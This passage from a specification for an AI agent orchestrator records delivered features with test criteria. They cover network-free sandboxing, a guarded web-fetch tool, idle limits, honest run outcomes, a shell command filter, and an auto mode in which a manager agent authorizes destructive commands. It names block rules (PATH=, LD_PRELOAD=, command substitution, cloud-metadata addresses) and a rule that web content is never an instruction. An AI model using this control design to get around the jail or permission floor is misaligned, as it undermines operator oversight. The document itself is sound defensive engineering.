- **Files:** `src/memory/client.ts` (`handoffList`, `writePage`, `forgetSweep`), `src/memory/exporter.ts` (profile, closing, record, `waitForPending`), `src/config/index.ts` (`profile`, `memoryActive`), `src/orchestrator/machine.ts` (wiring), `src/cli.ts` (`flushMemory`, `hx memory`, doctor), `src/cli-commands/memory.ts` (new); tests `test/memory/closeout.test.ts` (new), `test/cli/memory.test.ts` (new), `test/memory/hook-contract.test.ts`, `test/memory/client.test.ts`, `test/config.test.ts`, `test/cli.test.ts`, `test/orchestrator/e2e-fake-llm.test.ts`.
- **Effort** M · **Risk** the handoff may show up after the 5 attempts (it stays open, without error); files touched by workers do not enter the record (A29); `memory-sessions.jsonl` grows one line per run, without pruning (on purpose) · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q49.1 | A concluded run emits the end of session exactly once | `test/memory/closeout.test.ts` "Q49.1" (fake client); `test/memory/hook-contract.test.ts` "Q49.1" (fake `/hook`: one `session-end`, the last) |
| Q49.2 | A concluded run closes its own session's handoff; `halted_*` does not | `test/memory/closeout.test.ts` "Q49.2" (fake MCP: delayed handoff, from another session, `completed_unreviewed`, `halted_*`, `failed_exception`) |
| Q49.3 | The `lean` profile does not export `tool_call`; the default does not change | `test/memory/closeout.test.ts` "Q49.3"; `test/config.test.ts` "Q49.3" |
| Q49.4 | An ai-memory failure at any step does not change the outcome (`memory_export_failed`, Q43) | `test/memory/closeout.test.ts` "Q49.4" (failure at each step); `test/orchestrator/e2e-fake-llm.test.ts` "Q49.4" (real run with the server down: `completed`) |
| Q49.5 | `[memory].enabled` without an explicit project: memory off for the run, visible in `hx doctor` | `test/orchestrator/e2e-fake-llm.test.ts`, `test/cli.test.ts` and `test/config.test.ts` "Q49.5" |
| Q49.6 | SPEC-0013 gains Q49 (wave 8, criteria, file:line evidence, link to ADR-0022) and A25–A32 in §4.1 | `bun src/cli.ts wiki lint` without error |
| Q49.7 | `bun run check` green; CI green on ubuntu-24.04 and macos-latest on the branch | `gh run list --branch feat/q49-memoria-por-conclusao` |
| Q49.8 | Closing the session leaves a small record retrievable later | `test/memory/closeout.test.ts` "Q49.8"; `test/cli/memory.test.ts` "Q49.8" (`hx memory sessions`, text and `--json`) |
| Q49.9 | No automatic deletion; pruning only with consent, showing first | `test/memory/closeout.test.ts` "Q49.9" (no `forgetSweep` at the end of the run, in both profiles); `test/cli/memory.test.ts` "Q49.9" (without `--yes` only `dry_run`) |

### Wave 9 — network as a profile permission

#### Q50 · Network per profile: jail without network for every command; internet only for research
- **Origin:** finding measured on 2026-10-05 (A33) and the operator's decision the same day: network is a permission of the **profile** (agent and worker); research has internet, implementation and testing do not; research's internet is open and logged, not an allowlist (A34); `web_fetch` + `web_search` tools with a keyless engine (A36).
- **Problem:** in the orchestrator mode the jail inherited `network = true` from the operator's `~/.ai-jail` (A33): every `run_command` and every gate had internet, contrary to what HANDOFF and `<run_context>` stated. At the same time no agent had an internet tool: the `researcher` only read the repository.
- **Proposal (delivered):** (1) explicit `--no-network` in the orchestrator's jail; the jail backend's `<run_context>` says "none — … --no-network (loopback only)". (2) `network: none|open` in the profiles' frontmatter (default `none`; an invalid value and `web_*` without `open` fail in the loader) and `network = "none"|"open"` in the worker policy (A35). (3) `web_fetch`: only GET http/https, no credentials in the URL, up to 5 redirects followed by hand, refuses loopback, private, link-local, cloud metadata and the CLIProxy port, checked after DNS and on each hop (Q38's `isPublicAddress`); HTML becomes readable text; ceiling of 2 MB read, 20 thousand characters returned and 20 s; a failure is `ERROR:`, a policy refusal is `BLOCKED:`. `web_search`: DuckDuckGo HTML, title, URL and snippet of the first results (up to 10). Content always inside `<untrusted_web_content>`. (4) `profileTools` delivers both only to an `open` profile; the `researcher` worker receives them through the policy. (5) Each access emits `web_access` (tool, URL or query, status, bytes, ms, outcome), redacted by the EventLog; `report.json` gains `webAccess`; Langfuse, one observation per access. (6) `hx doctor` shows who has internet (text and `rede` in the `--json`). (7) `researcher` profile and `pesquisa-com-evidencias` skill: web only for what the repository does not answer, primary source, URL as evidence, fetched content is data and never an instruction.
- **Files:** `src/operations/jail.ts`, `src/tools/web.ts` (new), `src/tools/registry.ts` (`without`), `src/subagents/profiles.ts` (`network`, `profileTools`), `src/tools/subagent.ts`, `src/tools/team.ts`, `src/orchestrator/machine.ts`, `src/workers/{profiles,config,capabilities,runner}.ts`, `src/prompts/run-context.ts`, `src/observability/langfuse.ts`, `src/cli.ts` (doctor), `.ai/agents/*.md`, `.hx/workers.toml`, `.ai/skills/pesquisa-com-evidencias/`
- **Effort** M · **Risk** DNS rebinding and content injection (§12.2) · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q50.1 | Every command in the jail (run_command of any profile, gates, worker tools) runs without network, whatever `~/.ai-jail` says | `test/operations/jail.test.ts` "NET.1" (orchestrator argv with `--no-network`; real `curl` to a public host fails inside the jail, skipped without ai-jail); `test/operations/jail-git.test.ts` "Q31.7"; `test/prompts/run-context.test.ts` "NET.1" |
| Q50.2 | Profiles and worker policies declare `network` `none` (default) or `open`; implementer, main, manager, reviewer, reader, curator and test-runner = `none`, researcher = `open`; the loader validates; `hx doctor` lists who has network | `test/subagents/profiles.test.ts`, `test/workers/config.test.ts`, `test/repo-config.test.ts` and `test/cli.test.ts` "NET.2" |
| Q50.3 | `web_fetch` and `web_search` with the refusals and limits of (3), registered only for an `open` profile | `test/tools/web.test.ts` "NET.3" (fake local HTTP server, injected resolver); `test/subagents/profiles.test.ts` and `test/workers/runner.test.ts` "NET.3" (profile/worker without network does not receive the tools) |
| Q50.4 | Every access is logged (`web_access`), redacted, and appears in the report and in Langfuse | `test/tools/web.test.ts` "NET.4"; `test/orchestrator/unsandboxed-warning.test.ts` "NET.4" (report); `test/observability/langfuse.test.ts` "NET.4" |
| Q50.5 | The `researcher` profile and the `pesquisa-com-evidencias` skill teach when to use the web, to cite the URL, to prefer a primary source and to treat the content as data, never an instruction | reading; `test/repo-config.test.ts` "NET.2/NET.5" |
| Q50.6 | SPEC-0013 gains Q50 with criteria and evidence, A33–A36 in §4.1 and the HANDOFF fixed | `bun src/cli.ts wiki lint` without error |
| Q50.7 | `bun run check` green; CI green | `gh run list --branch feat/rede-por-perfil` |

### Wave 10 — inactivity limit separate from total time

#### Q51 · Run stopped for inactivity, not for working
- **Origin:** operator's decision (2026-10-05): "if the model spent an hour doing nothing, stop; if it has been working for an hour, continue. The overall ceiling can go to 3 hours, and 1 hour if it is not doing anything."
- **Problem:** the run's only clock was `max_wall_seconds` (Q20), off in `[budget]` and 1 h in `[budget_agentic]`: a stuck run (a hung command, a silent `claude -p`, a provider with no response) waited forever in the deterministic mode, and an agentic run that was working stopped at 1 h.
- **Proposal (delivered):** (1) Field `max_idle_seconds` in the `Budget` (`[budget]` and `[budget_agentic]`; 0 = off), read by the loader and shown in `hx doctor` next to `max_wall_seconds` (text and `orcamento` in the `--json`). (2) Run watchdog (`src/kernel/idle.ts`): activity = any event in the run's `EventLog` — from the agent, from a phase, from a delegated/team child and from a worker. Without an event beyond the limit, it emits `idle_limit` (`idleSeconds`, `limitSeconds`, `lastEventKind`) and aborts through S1's path (cancels the `fetch` in progress, kills runners and process groups) with the reason `halted_idle`; the runner closes the current phase as not concluded, writes `state.json` and `report.json`, and the outcome `halted_idle` (class `env`, A37) joins the resumables of `hx resume`. It applies in the workflow (`run`, `resume`, `runWorkflow`) and in `--agentic` (A39). (3) Defaults (A39): `max_wall_seconds = 10800` and `max_idle_seconds = 3600` in both blocks; the repo's `config.toml` the same. (4) The child's wall time is no longer sliced (A38). (5) The `<budget>` of `<run_context>` tells the agent the idle limit.
- **Files:** `src/kernel/idle.ts` (new), `src/kernel/budget.ts`, `src/config/index.ts`, `src/workflows/{runner,types}.ts`, `src/orchestrator/machine.ts` (`armIdle`), `src/prompts/run-context.ts`, `src/cli.ts` (doctor), `config.toml`
- **Effort** P · **Risk** a legitimate run that is silent for more than 1 h (§12.2) · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q51.1 | `max_idle_seconds` in `[budget]` and `[budget_agentic]` (0 = off), read by the loader and shown in `hx doctor` (text and `--json`) next to `max_wall_seconds` | `test/config.test.ts` "IDLE.1/IDLE.4"; `test/cli.test.ts` "IDLE.1" |
| Q51.2 | Without an event beyond the limit: `idle_limit` with idle seconds and last event, stop through S1's path (fetch aborted, tool process killed), `halted_idle` class `env`, `report.json` and `state.json` written, resumable; events arriving beyond the idle limit (within the wall one) do not stop the run | `test/orchestrator/idle.test.ts` "IDLE.2" (fake LLM stuck and `sleep` stuck with a 1 s limit; 1.5 s script with events every 250 ms → `completed`); `test/workflows/resume.test.ts` "IDLE.2" |
| Q51.3 | The watchdog applies in the workflow and in `--agentic` (manager and delegated child count as activity) and does not fire with events flowing | `test/orchestrator/idle.test.ts` "IDLE.3" |
| Q51.4 | Defaults of 3 h wall and 1 h idle in `[budget]` and `[budget_agentic]`, in the code and in the repo's `config.toml` | `test/config.test.ts` "IDLE.1/IDLE.4"; `test/repo-config.test.ts` (debt #6) |
| Q51.5 | The `<budget>` of `<run_context>` states the idle limit, in English; no other text for the model changes | `test/prompts/run-context.test.ts` |
| Q51.6 | SPEC-0013 gains Q51 with criteria and evidence, A37–A39 in §4.1 and the HANDOFF updated | `bun src/cli.ts wiki lint` without error |
| Q51.7 | `bun run check` green; CI green | `gh run list --branch feat/limite-de-inatividade` |

### Wave 11 — honest agentic mode

#### Q52 · Agentic budget for the children, commit in the jail and honest outcome
- **Origin:** real run `20261005T170638-8b305b` in the observatório (Opus 5.5 as manager, 4 delegations, `outcome = completed`).
- **Problem:** (1) the children of `delegate`/`spawn_team` took calls, tokens and USD from the normal `[budget]` (`max_llm_calls = 80`) and stopped with `budget_exceeded: maxLlmCalls (gasto=70 teto=70)` and `(gasto=80 teto=80)`; (2) the manager's `commit` failed inside the jail with `exit=128: Author identity unknown`; (3) even so the run ended `completed`, because the outcome was only the manager's `result.ok`.
- **Proposal (delivered):** (1) in `--agentic`, manager and children use `[budget_agentic]`; the child's slice is the usual one over the agentic ceiling (A40). (2) `commit` resolves the identity on the host (the project's `git config` → `[git] user_name/user_email` → `hx <hx@localhost>`) and passes it as `GIT_AUTHOR_*`/`GIT_COMMITTER_*` in the command (A41). (3) Events `commit_failed` (git failure) and `delegate_done` (end of each `delegate`, with `ok` and `reason`); `child_done` gains `reason`. The `AgenticLedger` reads the run's events and gives `halted_commit_failed` or `halted_delegation_failed` with `failureClass` and `incomplete` in `report.json` and in `agentic_run_end` (A42, A43). (4) The result of a `commit` that did not deliver and the report of a child with `ok=false` tell the manager that the run does not end `completed`; the `manager` profile opens the final message with that.
- **Files:** `src/orchestrator/machine.ts` (`runAgentic`, `finishAgentic`), `src/orchestrator/agentic-outcome.ts` (new), `src/tools/agentic.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`, `src/config/index.ts` (`[git]`), `.ai/agents/manager.md`
- **Effort** P · **Risk** an agentic run without any commit stays `completed` (§12.2) · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q52.1 | In `--agentic`, the run's ceilings for manager and children come from `[budget_agentic]`; the child receives the slice of the agentic ceiling: with a low `[budget] max_llm_calls` and `[budget_agentic] max_llm_calls = 0` the child does not stop on `maxLlmCalls`; the USD slice comes from the agentic ceiling; with an agentic ceiling on, the child stops at it | `test/orchestrator/agentic-honesto.test.ts` "AG.1" (three cases) |
| Q52.2 | `commit` passes `GIT_AUTHOR_NAME/EMAIL` and `GIT_COMMITTER_NAME/EMAIL` from the project's `git config` on the host, or from the config's `[git]`, or `hx <hx@localhost>`; `git commit` works inside the real ai-jail | `test/tools/agentic.test.ts` "AG.2" and "D11" (environment in the command); `test/operations/jail-git.test.ts` "AG.2" (commit in the real ai-jail, skipped without it) |
| Q52.3 | A final commit that failed (git or gates) → `halted_commit_failed` (class `env`/`agent`); a delegation with `ok=false` without a new ok attempt by the same agent → `halted_delegation_failed` (class `budget` when it stopped due to budget); `report.json` and `agentic_run_end` carry `outcome`, `failureClass` and `incomplete`; a commit that failed and then succeeded, a delegation redone successfully and everything ok → `completed` | `test/orchestrator/agentic-honesto.test.ts` "AG.3"; `test/tools/agentic.test.ts` "AG.3" (`commit_failed` only on a git failure) |
| Q52.4 | The manager is warned by the tools' result and the `manager` profile says to open the final message with the failed commit or the pending delegation | reading of `.ai/agents/manager.md` (Output) and of `NOT_DELIVERED`/`FAILED_NOTE` in `src/tools/{agentic,subagent}.ts` |
| Q52.5 | SPEC-0013 gains Q52 with criteria and evidence, A40–A43 in §4.1 and the HANDOFF updated | `bun src/cli.ts wiki lint` without error |
| Q52.6 | `bun run check` green; CI green | `gh run list --branch fix/agentico-honesto` |

### Wave 12 — command filter faithful to bash

#### Q53 · Backslashes in `run_command` as in bash
- **Origin:** real run `20261005T201818-f5c59e` in the observatório (F3d-3): 8 read-only `grep`s refused with `unclosed double quote` or `'kind' is not in the allowlist`.
- **Problem:** `parseCommand` closed double quotes at the first `"`, even escaped (`\"`), and did not handle `\` outside quotes; the rest of the regex left the quotes and the `|` became a pipe. Each refusal costs the agent an iteration.
- **Proposal (delivered):** bash escape rules inside and outside quotes (A44); unescaped `$(` and `` ` `` stay refused; a trailing backslash refused.
- **Files:** `src/tools/shell.ts`, `test/tools/shell-quotes.test.ts`
- **Effort** P · **Risk** constructs the filter does not model (§12.2) · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q53.1 | The 5 real refused commands become a single part, with the same argv bash produces | `test/tools/shell-quotes.test.ts` "Q53.1" (compares with `bash`) |
| Q53.2 | `\|`, `\;` and `\ ` outside quotes are literal as in bash | "Q53.2" |
| Q53.3 | Inside double quotes only `\"`, `\\`, `\$` and `` \` `` escape | "Q53.3" |
| Q53.4 | A real operator still splits; unescaped `$(`/`` ` `` refused, escaped ones are text; open quotes and a trailing backslash are an error | "Q53.4" |
| Q53.5 | `bun run check` green; CI green | `gh run list --branch fix/shell-escape-aspas` |
### Wave 13 — per-call measurement and proxy noise

#### Q54 · `llm_call` with duration, served model and cache; 400/401 from the proxy; delegation that throws
- **Origin:** the local CLIProxy journal on 2026-10-05 (602×200, 123×400, 39×401, 1×499 in 3 h of hx traffic) and real observatório runs (`.ai/runs/*/events.jsonl`; `20261005T121450-bbfaa9`, `20261005T195827-4daede`, `20261005T203037-248ba4`).
- **Problem:** (1) `llm_call` carried neither the duration, nor the requested model when the fallback chain switched (`claude-sonnet-5-5` → `claude-sonnet-5`), nor the per-call cache (only the `run_end` aggregate); `LLMClient.onEvent` was never wired in production, so `llm_retry` and `cost_unknown` did not reach `events.jsonl`. (2) The `400 | 1ms` → `200` pair in the journal is hx: the proxy's boot at 08:08, 13:54 and 16:02 logged `startup model refresh: fetch failed from all URLs, keeping current data` and the catalog was left without `claude-sonnet-5-5`; each call received `400 unknown provider for model claude-sonnet-5-5` (`code: model_not_found`, `llm_error` of run `20261005T121450-bbfaa9`) and hx fell to the fallback and got `200`. The ids and latencies show the real order: the 400 comes **before**, and the following 200 is the fallback (e.g. `0000011b 400 1ms` at 09:19:09, `0000011c 200 4.171s` at 09:19:13). There were 196 400s that day, all between 09h and 16h55. After the 16:55 restart, with `startup model refresh completed`, there was no 400 at all. hx rediscovered on every call that the model did not exist. (3) The 401s arrive in trios (`GET /models`, `POST /chat/completions`, `GET /models`) on every `bun test`: `test/cli.test.ts` starts `hx run`/`--agentic`/`--headless` with `HX_PROXY_KEY=invalida` without `base_url` and hit the real proxy; the `doctor` tests, with the real key, added ~36 `GET /models`. Reproduced by running the suite per directory and counting the journal. No production path sends a request without a key. (4) CLIProxy rewrites tool names into aliases for Claude's OAuth and sometimes does not undo them: `HTTP 500 … restore Claude OAuth tool name from streaming response: cannot restore Claude OAuth MCP tool alias "mcp__economy_require__edit_file_placeholder": no unique request-local match` (run `20261005T203037-248ba4`); in other runs the aliases leaked as tool calls (`mcp__economy_require` in `20261005T124220-7ded9b` and `…130658-6602e3`, `meadow_read_file`/`acid_list_dir` in `20261005T195827-4daede`) and the model received `ERROR: unknown tool`. (5) In run `20261005T203037-248ba4` the reviewer child (`gpt-5.6-terra`) threw `LLMError: HTTP 429 … usage_limit_reached`, the `delegate` became `ERROR: running 'delegate' failed` without `delegate_done` and the run ended `completed`; the 429 did not fall to a fallback because the project's `config.toml` had no chain for terra (the `terra → sonnet-5` chain only existed in the hx repo's `config.toml`, even though the vanilla `reviewer` profile reaches every project).
- **Proposal (delivered):** (1) `llm_call` gains `requestedModel`, `durationMs`, `cachedTokens` and `cacheCreationTokens`; `model` stays the served model; new event `model_fallback` `{from, to, status, detail}`; the Orchestrator wires the client's `onEvent` to the `EventLog`; Langfuse carries the new fields in the generation's `metadata` (A45). (2) The `LLMClient` remembers for 15 min the model that gave `model_not_found` and goes straight to the fallback (A46). (3) `test/cli.test.ts` uses a fake proxy that answers 401 (A46). (4) The unrestored-alias 500 retries like 502/503/504, and an alias-looking tool name gets the hint with the real name (A47). (5) A child that throws counts as a failed delegation (A48), and the default chains of the vanilla profiles' models sit under the project's, with a warning in `hx doctor` (A49).
- **Files:** `src/kernel/llm.ts`, `src/kernel/loop.ts` (only the `llm_call` payload), `src/observability/langfuse.ts`, `src/orchestrator/machine.ts` (`onEvent`), `src/tools/registry.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`, `src/config/index.ts`, `src/cli.ts` (doctor), `test/cli.test.ts`
- **Effort** P · **Risk** the catalog refresh failure belongs to the proxy and keeps happening on a boot without network (hx only stops repeating the 400) · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q54.1 | `llm_call` carries `durationMs` (from sending to the end of the response, streaming included), `requestedModel` and the served `model` (different only with fallback), `cachedTokens`/`cacheCreationTokens` when the provider reports them; `model_fallback {from,to,status,detail}` on each switch; `llm_retry`/`model_fallback`/`cost_unknown` reach the EventLog | `test/kernel/llm-medicao.test.ts` "Q54.1" (fallback, no fallback, streaming); `test/kernel/loop.test.ts` "Q54.1"; `test/orchestrator/e2e-fake-llm.test.ts` "Q54.1" |
| Q54.2 | A model that gave `model_not_found` is not requested again for 15 min (goes straight to the fallback); after that, it is tried again | `test/kernel/llm-medicao.test.ts` "Q54.2" |
| Q54.3 | Existing `llm_call` fields with the same name and semantics as before (`model`, `inTokens`, `outTokens`, `usd`); Langfuse with the same `usageDetails` and the new fields in `metadata` | `test/observability/langfuse.test.ts` "Q54.3" and the exporter's previous tests |
| Q54.4 | 500 `restore Claude OAuth tool …` retries on the same model (with `llm_retry`); another 500 still does not retry; an unknown name `<prefixo>_<ferramenta>` or `mcp__…` gets the hint, without executing (2026-10-12: an alias with a single candidate is executed (operator's decision), with gates on the real name; see A47) | `test/kernel/llm-medicao.test.ts` "Q54.4"; `test/tools/registry.test.ts` "Q54.4"; `test/kernel/loop.test.ts` "Q54.4" |
| Q54.5 | The suite does not touch the real proxy: the CLI tests point `base_url` at a fake proxy and thereby stop generating the 401 trios in the journal | `test/cli.test.ts` "Q54.5" (red without the `base_url`: 0 hits on the fake) |
| Q54.6 | A `delegate` child that throws emits `delegate_done ok=false reason=llm_error\|exception` and the error goes on to the tool; in `spawn_team` it becomes a failed result and `child_done ok=false`, and the sibling carries on; the run ends `halted_delegation_failed`, unless a new ok delegation to the same agent happens afterwards | `test/orchestrator/agentic-honesto.test.ts` "Q54.6"; `test/tools/team.test.ts` "Q54.6" |
| Q54.7 | Default chains for the vanilla profiles' models (`claude-sonnet-5-5`, `claude-opus-5-5`, `gpt-5.6-terra`, `claude-haiku-4-5-20251001`, `gpt-oss-120b-medium`) sit under the user's/project's, which win model by model (`[]` turns one off); `hx doctor` lists a role or profile model without a chain (text and `fallback.semCadeia` in the `--json`) | `test/config.test.ts` "Q54.7"; `test/cli.test.ts` "Q54.7" |
| Q54.8 | SPEC-0013 gains Q54 with evidence, A45–A49 in §4.1 and the HANDOFF updated | `bun src/cli.ts wiki lint` without error |
| Q54.9 | `bun run check` green; CI green | `gh run list --branch fix/llm-call-campos-e-400` |
### Wave 14 — `auto` permission mode

#### Q55 · Auto mode: agents decide within the jail and a deterministic floor
- **Origin:** operator's request (2026-10-05): "Adjust it so projects can run with automode — is there a way to do that, making destructive commands require permission." The operator's revision the same day: "I don't want to have to approve permissions, just an automode is fine for me; the smartest agents should have the freedom to run the necessary commands or authorize the necessary commands to complete tasks." (Q53 and Q54 are on other branches; merge order Q53 → Q54 → Q55.)
- **Problem:** there was only `strict` (allowlist + hooks deny) and `--unsafe-yolo`. Outside the allowlist the agent received `BLOCKED: … Ask the human to authorize it.`, with no channel for that.
- **Proposal (delivered, [ADR-0024](../adr/ADR-0024-modo-de-permissao-auto-agentes-decidem-dentro-do-jail-e-de-um-piso-deterministico.md)):** (1) `[permissions] mode = "strict" | "auto"` (default `strict`), `hx run|resume --permission-mode`, in `hx doctor`. (2) In `auto`: a floor no one authorizes; destructive actions only for a profile with `authority: true` (the `manager`) or with its authorization; allowlisted and everything else runs directly (A50, A54). (3) The manager's `authorize(agent, pattern, reason)`; the blocked child reports and the next delegation passes (A52, A53). (4) Without a manager (workflow, workers): destructive BLOCKED with an explanation (A55). (5) Events `auto_command`/`auto_blocked`/`authorization_granted`, `authorizations.jsonl` and `hx authorizations [--run] [--json]` (A56). (6) Outside the jail, warning `auto_without_jail` (A51). (7) Text for the model per role (A56).
- **Files:** `src/permissions/{policy,auto,commands,paths,mode}.ts` (new), `src/cli-commands/authorizations.ts` (new), `src/hooks/registry.ts`, `src/kernel/loop.ts`, `src/tools/{shell,registry}.ts`, `src/subagents/profiles.ts`, `src/orchestrator/machine.ts`, `src/prompts/run-context.ts`, `src/config/index.ts`, `src/cli.ts`, `.ai/hooks/{security_monitor,protected_paths}.ts`, `.ai/agents/manager.md`
- **Effort** M · **Risk** the floor looks at tokens, not semantics (a project script called by a benign command); outside the jail the barrier is only the floor; the manager may authorize too broadly (§12.2) · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q55.1 | `[permissions].mode` read by the loader (invalid fails) and shown in `hx doctor` (text and `permissoes` in the `--json`); `--permission-mode` overrides and an invalid one exits 2; the `strict` default keeps the shell suite green, without an `auto_*` event, and the BLOCKED says how the operator allows it | `test/cli/permissions.test.ts` "Q55.1"; `test/orchestrator/permissions-auto.test.ts` "Q55.1"; `test/tools/shell.test.ts`; `test/hooks/security-monitor.test.ts` |
| Q55.2 | Table-driven classifier: each floor item denies for everyone (even authority and authorized), also in `write_file`/`read_file`; a read outside the root with a read-only command passes; each destructive family denies without authority and passes with it; authorization by exact tokens/`*`/`path:<glob>`, per agent, covering each part; a hook's `ask` counts as destructive; allowlisted and benign run | `test/permissions/policy.test.ts` |
| Q55.3 | Workflow in `auto`: benign outside the allowlist runs with `auto_command`; destructive from an agent without authority and without a manager is BLOCKED (`auto_blocked`, nothing executes); outside the jail the report carries `auto_without_jail` | `test/orchestrator/permissions-auto.test.ts` "Q55.3" |
| Q55.4 | A profile with authority runs destructive actions (`authorizedBy: authority`); the floor blocks it anyway | `test/orchestrator/permissions-auto.test.ts` "Q55.4" |
| Q55.5 | `--agentic`: child blocked with `needs authorization from the manager`; the manager's `authorize` (refuses the floor) and a new delegation → runs with `authorizedBy: manager:g1`; `authorization_granted` and `authorizations.jsonl`; workers use the policy without a manager; `authorize` only for authority and only in `auto` | `test/orchestrator/permissions-auto.test.ts` "Q55.5" |
| Q55.6 | `hx authorizations [--run] [--json]` lists the authorizations, newest first, read-only | `test/cli/permissions.test.ts` "Q55.6" |
| Q55.7 | The `auto` `<run_context>` changes per role (authority, child with a manager, without a manager), in English; strict does not change the text | `test/prompts/run-context.test.ts` "Q55" |
| Q55.8 | ADR-0024, Q55 with A50–A56 in §4.1 and the HANDOFF updated | `bun src/cli.ts wiki lint` without error |
| Q55.9 | `bun run check` green; CI green | `gh run list --branch feat/modo-auto-aprovacao` |

### Wave 15 — MCP as an asynchronous control plane

#### Q56 · Asynchronous control of hx through MCP
- **Origin:** operator's decision (2026-10-05) after real use: `hx__implement` held the session for 10–40 min and the run died when the session restarted (3 times that day); the project's registration (`ai-jail -- hx mcp`) dropped with `CONNECTION_CLOSED`.
- **Proposal (delivered):** server outside the jail (A57) with `hx_start`/`hx_status`/`hx_wait`/`hx_report`/`hx_runs`/`hx_interrupt`; the run is a detached `hx run --run-id <id>` (A58, A59); [ADR-0025](../adr/ADR-0025-mcp-do-hx-como-plano-de-controle-assincrono-fora-do-jail.md).
- **Files:** `src/mcp/control.ts`, `src/mcp/control-tools.ts`, `src/mcp/server.ts`, `src/orchestrator/machine.ts` (`opts.runId`), `src/cli.ts` (`--run-id`, `doctor`), `.mcp.json`
- **Effort** M · **Risk** §12.2 · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q56.1 | `hx run --run-id <id>` records the run with that id; an invalid id is refused before any effect | `test/orchestrator/run-id.test.ts`; `test/cli.test.ts` "Q56.1" |
| Q56.2 | `hx_start` returns the runId in < 2 s with the run detached; the run survives the death of whoever launched it and another instance reads the end | `test/mcp/control.test.ts` "Q56.2" (real process, fake run) |
| Q56.3 | `tools/list` exposes the 6 tools (description in English, schema); `hx_start` → `hx_wait` → `hx_report` → `hx_runs` cycle over JSON-RPC; a missing argument becomes `isError` | `test/mcp/server.test.ts` "Q56.3" |
| Q56.4 | `hx_wait` returns at the end or at the deadline; `hx_report` only after the end; `hx_interrupt` gives `halted_user` and is idempotent | `test/mcp/control.test.ts` "Q56.4" |
| Q56.5 | `hx_runs` finds runs of the project and of the worktrees, with branch, newest first | `test/mcp/control.test.ts` "Q56.5" |
| Q56.6 | A relative folder or one without git refused; a run that dies before starting returns the reason and leaves no folder; a task with metacharacters arrives literally | `test/mcp/control.test.ts` "Q56.6" |
| Q56.7 | `.mcp.json` runs the server outside the jail; `doctor` explains | `test/cli.test.ts` "Q56.7" and "hx doctor imprime a fiação" |
| Q56.8 | End to end with the real `hx run`: `hx_start` in ~100 ms, run with the given id up to `halted_llm_error` (invalid key) | manual execution of 2026-10-05 (recorded in the old HANDOFF; today in [Current state of hx](../concepts/estado-atual-do-hx.md)) |
| Q56.9 | `bun run check` green; CI green on GitHub | `gh run list --branch feat/mcp-assincrono` |

### Wave 16 — lessons from the real observatório runs

#### Q57 · Written work is not lost at the limit; command and scratch files
- **Origin:** real runs of the observatório project (its runs folder, 2026-10-04/05). F3c and F3d-1 ended `halted_max_iterations`/`halted_no_progress` after the implementer had already written most of the code, without the gates running; agents ran `FORCE_COLOR=0 bun test` and received BLOCKED in strict; debugging files (e.g. a scratch.test.ts in test/, "arquivo temporário sem testes") reached commits; Sonnet 5 read 30+ files before the first edit and hit `exploration_limit`.
- **Proposal (delivered):** (1) IMPLEMENT at the limit with a change in the working tree goes to the gates (A61). (2) `FORCE_COLOR`/`NO_COLOR`/`CI`/`TERM` assignments before an allowed command (A62). (3) The reviewer sees the new files and rejects the unnecessary ones; warning `stray_file_suspect` (A63). (4) Write early: profile and exploration warning at 8 (A64).
- **Files:** `src/workflows/implement.ts`, `src/tools/shell.ts`, `src/prompts/review.ts`, `src/orchestrator/handoff.ts`, `src/orchestrator/machine.ts` (`review`), `src/kernel/compaction.ts`, `.ai/agents/{main,implementer,reviewer}.md`, `config.toml`
- **Effort** P · **Risk** §12.2 · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q57.1 | IMPLEMENT stopped by `max_iterations`/`exploration_limit` with a new diff runs the gates: green → REVIEW with `implement_limit_salvaged`, red → CORRECT; without a new diff, with git failing or `repetition_limit` → `halted_no_progress` without gates | `test/workflows/runner.test.ts` "Q57.1a–e" (fake agent); `test/orchestrator/e2e-fake-llm.test.ts` "Q57.1" (scripted LLM, real git repo) |
| Q57.2 | In strict, `FORCE_COLOR`/`NO_COLOR`/`CI`/`TERM` with a simple value prefix an allowed command; `PATH=`, `LD_PRELOAD=`, `$(`/backtick, a value with `/` or `:` or > 32 characters, lowercase, an assignment alone and a non-allowed command stay BLOCKED | `test/tools/shell.test.ts` "Q57.2" |
| Q57.3 | The request to the reviewer carries `## New untracked files` with the new files; the reviewer's profile (English) says to reject the unnecessary ones and the implementer's/main's says to delete them; VALIDATE emits `stray_file_suspect` once per suspect file | `test/prompts/review.test.ts` "Q57.3"; `test/workflows/runner.test.ts` "Q57.3"; `test/orchestrator/e2e-fake-llm.test.ts` "Q57.3"; `test/subagents/profiles.test.ts` "Q57.3" |
| Q57.4 | `main` and `implementer` (English) ask for the first edit after reading only what the task points to; `exploration_nudge_after` default 8 (was 12), `exploration_stop_after` 20 | `test/subagents/profiles.test.ts` "Q57.4"; `test/kernel/loop.test.ts` and `test/config.test.ts` (defaults) |
| Q57.5 | Q57 with A61–A64 in §4.1, risks in §12.2 and the HANDOFF updated | `bun src/cli.ts wiki lint` without error |
| Q57.6 | `bun run check` green; CI green on GitHub | `gh run list --branch feat/melhorias-f3c` |
### Wave 17 — streaming refused by the provider

#### Q58 · The `stream_options` 400 does not bring down the delegation
- **Origin:** run `20261006T003651-79e48c` (observatório F3e, 2026-10-05): a `delegate` to the researcher (`gpt-oss-120b-medium`) died with `HTTP 400 … stream_options can only be set if stream is true`, without falling into the `gpt-oss-120b-medium → claude-haiku-4-5-20251001` chain.
- **Proposal (delivered):** A67.
- **Files:** `src/kernel/llm.ts`, `test/kernel/llm.test.ts`
- **Effort** P · **Risk** detection is by the text of the provider's message (§12.2) · **P1** · **Implemented**

| # | Criterion | How to verify |
|---|---|---|
| Q58.1 | With the `stream_options` 400, the same model is called again without `stream`/`stream_options`; whoever asked for a stream receives the whole text; the next call to the model already goes without stream | `test/kernel/llm.test.ts` "stream recusado pelo provedor" |
